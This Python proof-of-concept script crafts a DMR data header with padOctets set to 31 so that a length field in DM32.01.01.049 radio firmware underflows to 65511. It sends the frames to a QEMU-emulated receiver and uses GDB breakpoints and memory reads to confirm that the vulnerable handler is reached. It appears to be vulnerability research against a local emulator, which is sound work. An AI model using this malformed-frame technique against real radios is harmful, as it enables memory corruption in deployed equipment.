#!/usr/bin/env python3
"""
F5 (padOctets uint16 underflow) OTA reachability — DM32.01.01.049, QEMU RX shim.

padOctets=31 in h[9] bits[4:0] -> uint16(10-4-31) = 65511 stored as length.
GDB bp at dmr.block confirms the TSDK block handler is reached.

PASS: bp fires AND/OR LEN_ADDR >= 0xF000 (after session finalization)
PARTIAL: bp fires, length>612 guard clears field before SAP dispatch
FAIL: bp never fired (frame rejected)

Usage: python3 poc_padoctets_qemu.py
"""
import os, socket, struct, sys, time
from pathlib import Path

ROOT    = Path('/Users/kfinisterre/Desktop/PromiscRadioFoundary')
UWUROOT = Path('/Users/kfinisterre/Downloads/BaofengPromiscUwU')
sys.path.insert(0, str(ROOT / 'tools'))
sys.path.insert(0, str(ROOT / 'lib'))
sys.path.insert(0, str(UWUROOT / 'tools'))

os.environ.setdefault('QEMU_BINARY',
    str(UWUROOT / 'build/emulator/qemu/build/qemu-system-cskyv2'))
os.environ.setdefault('QEMU_BIOS',
    str(UWUROOT / 'build/emulator/qemu/pc-bios'))

from qemu_runtime import machine, freeport
from gdb_rsp import read_pc
from dbg2_client import Dbg
from test_hardware_stock_matrix import ReliableLink
import dmr_fec as C
from dmr_packets import make_confirmed_block, payload_crc32

LABEL    = 'DM32.01.01.049-03107b6f600e'
IMAGE    = ROOT / ('build/release/debug-receivers/' + LABEL + '/qemu/QEMU_ONLY_receiver.bin')
CODEPLUG = UWUROOT / 'build/release/standalone/fixtures/QEMU_ONLY_bench-codeplug.bin'

DMR_BLOCK  = 0x0302542c
LEN_ADDR   = 0x0003c2b4

DST_ID = 123
SRC_ID = 1
FREQ   = 145_525_000


def _crc16(data):
    return C.crc16_ccitt(data, init=0x0000, mask=0x3333)


def _build_header(nblocks, dst, src, sap, pad_octets):
    h = bytearray(10)
    h[0] = (1 << 7) | (1 << 6) | 0b0011
    h[1] = (sap & 0xF) << 4
    h[2:5] = dst.to_bytes(3, 'big')
    h[5:8] = src.to_bytes(3, 'big')
    h[8] = (1 << 7) | (nblocks & 0x7F)
    h[9] = pad_octets & 0x1F
    crc = _crc16(bytes(h))
    return bytes(h) + bytes([(crc >> 8) & 0xFF, crc & 0xFF])


def _dmr2(ftype, payload):
    return (b'DMR2' + struct.pack('>I', FREQ)
            + bytes([1, 0, ftype, len(payload)]) + payload.ljust(24, b'\x00'))


def main():
    if not IMAGE.exists():
        sys.exit('Image not found: ' + str(IMAGE))

    PAD_OCTETS = 31
    ip_data = bytes([0x45,0x00,0x00,0x1c,0x00,0x00,0x40,0x00,0x40,0x11])
    hdr = _build_header(nblocks=1, dst=DST_ID, src=SRC_ID, sap=4, pad_octets=PAD_OCTETS)
    hdr_frame = _dmr2(6, hdr)
    blk_frame = _dmr2(7, make_confirmed_block(ip_data, dbsn=0))

    print('[F5] padOctets=' + str(PAD_OCTETS) + ' -> DM32.01.01.049 via QEMU RF link')
    print('  h[9]=0x' + format(hdr[9],'02x') + ' padOctets=' + str(hdr[9]&31) + ', bp=0x' + format(DMR_BLOCK,'x'))
    expect = (10 - 4 - PAD_OCTETS) & 0xffff
    print('  expected len: uint16(10-4-' + str(PAD_OCTETS) + ') = ' + str(expect) + ' = 0x' + format(expect,'04x'))
    print()

    dmr_port = freeport()
    with machine(IMAGE, Path('/tmp/poc_padoctets.log'), extra_env={
        'DM32_ADC_CH2': '0x2e0', 'DM32_SPINOR': str(CODEPLUG),
        'DM32_DMR_LINK_BIND': dmr_port, 'DM32_DMR_LINK_PEER': freeport(),
    }) as (c, serial):
        c.command('Z0,' + format(DMR_BLOCK,'x') + ',2')
        c.send_packet('c')
        time.sleep(3)

        dbg = Dbg(ReliableLink('socket://127.0.0.1:' + str(serial), timeout=3, retries=2), chunk=32)
        before = dbg.readw(LEN_ADDR, 1, width=2)[0]
        print('  LEN_ADDR before : 0x' + format(before,'04x'))

        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.sendto(hdr_frame, ('127.0.0.1', dmr_port))
            time.sleep(0.05)
            s.sendto(blk_frame, ('127.0.0.1', dmr_port))

        c.sock.settimeout(5.0)
        bp_fired = False
        actual_pc = 0
        stop_reply = None
        try:
            stop_reply = c.read_packet()
            pc_method = read_pc(c)
            actual_pc = pc_method[0] if isinstance(pc_method, tuple) else pc_method
            at_block = (actual_pc == DMR_BLOCK)
            print('  GDB stop: ' + repr(stop_reply) + '  PC=0x' + format(actual_pc,'08x'))
            bp_fired = True
            # Remove bp, resume to let session finalize
            c.command('z0,' + format(DMR_BLOCK,'x') + ',2')
            c.send_packet('c')
            c.sock.settimeout(20.0)
            time.sleep(0.5)
        except Exception as e:
            print('  GDB: no stop within 5s (' + str(e) + ')')
            c.sock.settimeout(20.0)

        try:
            after = dbg.readw(LEN_ADDR, 1, width=2)[0]
        except Exception as e:
            print('  DBG2 read failed: ' + str(e))
            after = 0

        print('  LEN_ADDR after  : 0x' + format(after,'04x'))
        print()

        if bp_fired and after >= 0xF000:
            print('PASS -- delivery + uint16 underflow (.049 TSDK unpatched)')
            return 0
        elif bp_fired:
            print('PARTIAL -- block reached TSDK; length>612 guard cleared field')
            return 2
        else:
            print('FAIL -- dmr.block bp never fired')
            return 1

if __name__ == '__main__':
    sys.exit(main())
